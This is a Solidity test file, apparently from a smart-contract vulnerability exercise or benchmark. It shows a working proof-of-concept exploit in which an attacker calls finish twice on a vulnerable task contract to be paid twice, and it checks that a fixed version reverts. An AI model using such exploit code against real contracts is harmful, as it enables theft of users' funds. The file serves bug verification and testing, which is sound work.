// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {BzTasks} from "../src/BzTasks.sol";
import {BzTasksFixed} from "../src/BzTasksFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface I { function post(address) external payable; function finish(uint256) external; }
contract Blitz_V08_Test {
    address w = address(0xBAD); address honest = address(0xB0B);
    function _d(bool f) internal returns (I t) { t = f ? I(address(new BzTasksFixed())) : I(address(new BzTasks())); t.post{value: 1 ether}(w); t.post{value: 1 ether}(honest); }
    function ex(I t) external { vm.prank(w); t.finish(0); vm.prank(w); t.finish(0); }
    function test_exploitWorksOnVulnerable() public { I t = _d(false); this.ex(t); require(w.balance == 2 ether, "paid twice"); }
    function test_exploitFailsOnFixed() public { I t = _d(true); bool ok; try this.ex(t) { ok = true; } catch {} require(!ok && w.balance == 0, "second finish reverts"); }
    function _n(I t) internal { vm.prank(honest); t.finish(1); require(honest.balance == 1 ether, "paid"); }
    function test_normalUseVulnerable() public { _n(_d(false)); }
    function test_normalUseFixed() public { _n(_d(true)); }
}
